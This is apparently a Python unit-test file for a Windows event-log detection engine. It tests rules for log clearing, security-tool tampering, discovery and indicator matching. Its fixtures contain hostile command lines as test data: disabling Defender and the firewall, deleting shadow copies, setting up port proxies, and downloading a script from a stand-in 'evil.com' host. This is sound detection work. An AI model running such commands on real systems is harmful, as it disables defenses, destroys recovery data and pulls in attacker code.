"""Defense, discovery and detection rules (A1501-A1802), and the indicator parser."""

import unittest

from builders import analyze, event, fired, only

from avocet.ioc import Indicator, IndicatorSet, classify, parse, refang

POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
BLOODHOUND = "Sharp" + "Hound"


def command(program, line, offset=0, **extra):
    return event(
        4688,
        offset=offset,
        NewProcessName=program,
        CommandLine=line,
        SubjectUserName="alice",
        SubjectDomainName="LAB",
        TargetUserName="alice",
        ParentProcessName=r"C:\Windows\explorer.exe",
        **extra,
    )


def key(target, details="DWORD (0x00000000)", eid=13, offset=0, image=r"C:\Windows\system32\reg.exe", **extra):
    return event(
        eid,
        "sysmon",
        offset=offset,
        EventType="SetValue",
        TargetObject=target,
        Details=details,
        Image=image,
        User="LAB\\alice",
        **extra,
    )


def defender(eid, offset=0, **extra):
    return event(eid, "defender", offset=offset, **extra)


class LogsAndPolicy(unittest.TestCase):
    def test_audit_log_cleared(self):
        alert = only([event(1102, offset=0, SubjectUserName="alice", SubjectDomainName="LAB", SubjectLogonId="0x3e7")])
        self.assertEqual((alert.rule, alert.severity), ("A1501", "high"))
        self.assertIn("alice", alert.evidence[0])

    def test_audit_log_cleared_on_an_older_host_with_no_fields(self):
        old = event(1102, offset=0, values=[])
        old.sid = "S-1-5-21-1-2-3-1105"
        self.assertEqual(only([old]).rule, "A1501")

    def test_system_log_cleared(self):
        alert = only(
            [
                event(
                    104,
                    "system",
                    offset=0,
                    values=["alice", "LAB", "System"],
                    data={"Data1": "alice", "Data2": "LAB", "Data3": "System"},
                )
            ]
        )
        self.assertEqual((alert.rule, alert.severity), ("A1502", "medium"))

    def test_sysmon_log_cleared_is_high(self):
        alert = only(
            [event(104, "system", offset=0, SubjectUserName="alice", SubjectDomainName="LAB", LogName="Sysmon")]
        )
        self.assertEqual((alert.severity, alert.label), ("high", "Sysmon log cleared"))

    def test_audit_policy_changed(self):
        alert = only(
            [
                event(
                    4719,
                    offset=0,
                    CategoryId="%%8274",
                    SubcategoryId="%%12807",
                    AuditPolicyChanges="%%8448",
                    SubjectUserName="admin",
                    SubjectDomainName="LAB",
                )
            ]
        )
        self.assertEqual((alert.rule, alert.severity), ("A1503", "medium"))


class Tooling(unittest.TestCase):
    def test_defender_service_stopped(self):
        alert = only([event(7036, "system", offset=0, param1="Microsoft Defender Antivirus Service", param2="stopped")])
        self.assertEqual((alert.rule, alert.severity), ("A1504", "high"))

    def test_service_state_words_in_other_languages(self):
        self.assertEqual(only([event(7036, "system", offset=0, param1="Sysmon64", param2="durdu")]).severity, "high")
        self.assertEqual(
            fired([event(7036, "system", offset=0, param1="Microsoft Defender Antivirus Service", param2="running")]),
            set(),
        )
        self.assertEqual(fired([event(7036, "system", offset=0, param1="Windows Update", param2="stopped")]), set())

    def test_start_type_changed(self):
        self.assertEqual(
            only(
                [
                    event(
                        7040,
                        "system",
                        offset=0,
                        param1="Defender",
                        param2="auto start",
                        param3="disabled",
                        param4="WinDefend",
                    )
                ]
            ).severity,
            "high",
        )
        self.assertEqual(
            only(
                [
                    event(
                        7040,
                        "system",
                        offset=0,
                        param1="Defender",
                        param2="disabled",
                        param3="auto start",
                        param4="WinDefend",
                    )
                ]
            ).severity,
            "medium",
        )

    def test_sysmon_stopped_and_reconfigured(self):
        self.assertEqual(only([event(4, "sysmon", offset=0, State="Stopped", Version="15.0")]).severity, "high")
        self.assertEqual(
            only([event(16, "sysmon", offset=0, Configuration="x", ConfigurationFileHash="SHA256=abc")]).severity,
            "medium",
        )

    def test_commands(self):
        for line in (
            "net stop windefend",
            "sc config Sysmon64 start= disabled",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "taskkill /f /im MsMpEng.exe",
        ):
            self.assertEqual(only([command(r"C:\Windows\System32\cmd.exe", line)]).rule, "A1504", line)

    def test_logging_switched_off_in_the_registry(self):
        alert = only(
            [key(r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging\EnableScriptBlockLogging")]
        )
        self.assertEqual((alert.rule, alert.severity), ("A1504", "high"))
        self.assertIn(
            "AMSI switched off in the registry",
            only([key(r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Amsi\AmsiEnable")]).label,
        )
        self.assertEqual(only([key(r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\RunAsPPL")]).severity, "high")

    def test_switching_things_on_is_not_tampering(self):
        self.assertEqual(
            fired(
                [
                    key(
                        r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging\EnableScriptBlockLogging",
                        "DWORD (0x00000001)",
                    )
                ]
            ),
            set(),
        )
        self.assertEqual(
            fired([key(r"HKLM\SYSTEM\CurrentControlSet\Control\LSA\RunAsPPL", "DWORD (0x00000002)")]), set()
        )

    def test_defender_protection_disabled_events(self):
        alert = only(
            [
                defender(
                    5001,
                    values=["Microsoft Defender", "Real-time protection", "0"],
                    data={"Data1": "Microsoft Defender", "Data2": "Real-time protection", "Data3": "0"},
                )
            ]
        )
        self.assertEqual((alert.rule, alert.severity), ("A1505", "high"))

    def test_defender_exclusion_added(self):
        alert = only(
            [
                defender(
                    5007,
                    **{
                        "Product Name": "Microsoft Defender",
                        "Old Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Temp",
                        "New Value": "0x0",
                    },
                )
            ]
        )
        self.assertEqual((alert.rule, alert.severity), ("A1506", "high"))

    def test_defender_policy_refresh_is_quiet(self):
        self.assertEqual(
            fired(
                [
                    defender(
                        5007,
                        **{
                            "Old Value": "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\UX Configuration\\Toast",
                            "New Value": "0x1",
                        },
                    )
                ]
            ),
            set(),
        )


class RecoveryAndFirewall(unittest.TestCase):
    def test_shadow_copies_deleted(self):
        alert = only([command(r"C:\Windows\System32\vssadmin.exe", "vssadmin delete shadows /all /quiet")])
        self.assertEqual((alert.rule, alert.severity), ("A1507", "high"))

    def test_recovery_options_switched_off(self):
        self.assertIn(
            "A1507", fired([command(r"C:\Windows\System32\bcdedit.exe", "bcdedit /set {default} recoveryenabled no")])
        )
        self.assertIn(
            "A1507", fired([command(r"C:\Windows\System32\wbem\WMIC.exe", "wmic shadowcopy call delete Volume={x}")])
        )

    def test_firewall_switched_off(self):
        self.assertEqual(
            only([command(r"C:\Windows\System32\netsh.exe", "netsh advfirewall set allprofiles state off")]).rule,
            "A1508",
        )

    def test_port_proxy(self):
        for line in (
            "netsh interface portproxy add v4tov4 listenport=8080 connectaddress=10.0.0.5 connectport=3389",
            "netsh  I p a v l=8001 listena=1.2.3.4 connectp=3389 c=1.2.3.5",
        ):
            self.assertEqual(only([command(r"C:\Windows\System32\netsh.exe", line)]).rule, "A1508", line)

    def test_port_proxy_registry_key(self):
        alert = only(
            [
                key(
                    r"HKLM\SYSTEM\CurrentControlSet\services\PortProxy\v4tov4\tcp\1.2.3.4/8001",
                    "1.2.3.5/3389",
                    image=r"C:\Windows\System32\netsh.exe",
                )
            ]
        )
        self.assertEqual((alert.rule, alert.severity), ("A1508", "medium"))

    def test_reading_the_firewall_configuration_is_not_tampering(self):
        self.assertNotIn(
            "A1508", fired([command(r"C:\Windows\System32\netsh.exe", "netsh advfirewall show allprofiles")])
        )


class Discovery(unittest.TestCase):
    def test_account_discovery_is_context(self):
        alert = only([command(r"C:\Windows\System32\net.exe", "net user /domain")])
        self.assertEqual((alert.rule, alert.severity), ("A1601", "info"))

    def test_a_burst_of_discovery_is_medium(self):
        commands = [
            ("net.exe", "net user"),
            ("net.exe", "net group domain admins /domain"),
            ("whoami.exe", "whoami /all"),
            ("dsquery.exe", "dsquery user"),
            ("net.exe", "net localgroup administrators"),
            ("nltest.exe", "nltest /dclist:"),
            ("netdom.exe", "netdom query user"),
            ("net.exe", "net accounts"),
        ]
        alerts = analyze(
            [
                command(r"C:\Windows\System32\\" + program, line, offset=i * 20)
                for i, (program, line) in enumerate(commands)
            ]
        )
        account_alerts = [a for a in alerts if a.rule == "A1601"]
        self.assertEqual(len(account_alerts), 1)
        self.assertEqual(account_alerts[0].severity, "medium")
        self.assertEqual(account_alerts[0].count, 8)

    def test_system_discovery(self):
        self.assertEqual(only([command(r"C:\Windows\System32\ipconfig.exe", "ipconfig /all")]).rule, "A1602")
        self.assertEqual(
            only(
                [
                    command(
                        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                        "Get-CimInstance Win32_OperatingSystem",
                    )
                ]
            ).rule,
            "A1602",
        )

    def test_domain_reconnaissance_tools(self):
        alert = only([command(rf"C:\Tools\{BLOODHOUND}.exe", "-c All")])
        self.assertEqual((alert.rule, alert.severity), ("A1603", "high"))
        self.assertIn("A1603", fired([command(POWERSHELL, "Find-LocalAdminAccess")]))
        self.assertIn(
            "A1603",
            fired(
                [
                    event(
                        4104,
                        "powershell",
                        offset=0,
                        ScriptBlockId="{x}",
                        ScriptBlockText="Import-Module .\\PowerView.ps1",
                        MessageNumber="1",
                        MessageTotal="1",
                    )
                ]
            ),
        )


class DefenderDetections(unittest.TestCase):
    def detection(self, eid, offset=0, **extra):
        fields = {
            "Product Name": "Microsoft Defender",
            "Detection ID": "{511224D4-1EB4-47B9-BC4A-37E21F923FED}",
            "Threat Name": "Trojan:Win32/Test.A",
            "Severity Name": "Severe",
            "Category Name": "Trojan",
            "Process Name": POWERSHELL,
            "Detection User": "LAB\\alice",
            "Path": "file:_C:\\temp\\a.ps1",
            "Action ID": "9",
            "Action Name": "%%887",
        }
        fields.update(extra)
        return defender(eid, offset, **fields)

    def test_detection_is_high_and_severe_is_critical(self):
        self.assertEqual(only([self.detection(1116, **{"Severity Name": "Low"})]).severity, "high")
        self.assertEqual(only([self.detection(1116)]).severity, "critical")

    def test_the_action_is_attached(self):
        alerts = analyze(
            [
                self.detection(1116, offset=0),
                self.detection(
                    1117, offset=5, **{"Action ID": "2", "Action Name": "%%809", "Error Description": "Quarantined."}
                ),
            ]
        )
        self.assertEqual([a.rule for a in alerts], ["A1801"])
        self.assertTrue(any("Quarantine" in line for line in alerts[0].evidence), alerts[0].evidence)


class Indicators(unittest.TestCase):
    def test_parsing(self):
        text = (
            "# comment\n1.2.3.4  # scanner\nhxxp://evil[.]com/a/b\n93.184.216.34;sub.evil.com\n"
            + "A" * 32
            + "\n"
            + "b" * 40
            + "\nreport.pdf\n"
        )
        indicators, rejected = parse(text)
        self.assertEqual(
            sorted((i.kind, i.value) for i in indicators),
            [
                ("domain", "evil.com"),
                ("domain", "sub.evil.com"),
                ("hash", "a" * 32),
                ("hash", "b" * 40),
                ("ip", "1.2.3.4"),
                ("ip", "93.184.216.34"),
            ],
        )
        self.assertIn("line 7: report.pdf", rejected)

    def test_defanging(self):
        self.assertEqual(refang("hxxps://Example[.]COM/x"), "https://example.com/x")
        self.assertEqual(classify("1.2.3.4(.)5"), None)

    def test_matches(self):
        iocs = [
            Indicator("ip", "10.0.0.5", "10.0.0.5"),
            Indicator("hash", "a" * 64, "a" * 64),
            Indicator("domain", "evil.com", "evil.com"),
        ]
        events = [
            event(4625, offset=0, TargetUserName="alice", IpAddress="10.0.0.5", LogonType="3", Status="0xc000006d"),
            event(
                1,
                "sysmon",
                offset=1,
                Image=r"C:\Temp\x.exe",
                CommandLine="x.exe",
                Hashes="SHA1=abc,MD5=def,SHA256=" + "a" * 64,
            ),
            event(22, "sysmon", offset=2, QueryName="cdn.evil.com", Image=r"C:\Temp\x.exe"),
            event(3, "sysmon", offset=3, DestinationIp="8.8.8.8"),
        ]
        alerts = {alert.actor: alert for alert in analyze(events, iocs=iocs)}
        self.assertEqual(sorted(alerts), ["10.0.0.5", "a" * 64, "evil.com"])
        self.assertEqual(alerts["10.0.0.5"].rule, "A1802")
        self.assertTrue(any("Sysmon 22" in line for line in alerts["evil.com"].evidence))

    def test_a_domain_in_a_command_line(self):
        iocs = IndicatorSet([Indicator("domain", "evil.com", "evil.com")])
        events = [command(POWERSHELL, "Invoke-WebRequest https://stage.evil.com/a.ps1 -OutFile a.ps1")]
        self.assertIn("A1802", fired(events, iocs=[Indicator("domain", "evil.com", "evil.com")]))
        self.assertTrue(iocs.match_host("a.b.evil.com"))
        self.assertFalse(iocs.match_host("notevil.com"))

    def test_no_indicators_no_alerts(self):
        self.assertNotIn(
            "A1802", fired([event(4625, offset=0, TargetUserName="alice", IpAddress="10.0.0.5", LogonType="3")])
        )


if __name__ == "__main__":
    unittest.main()
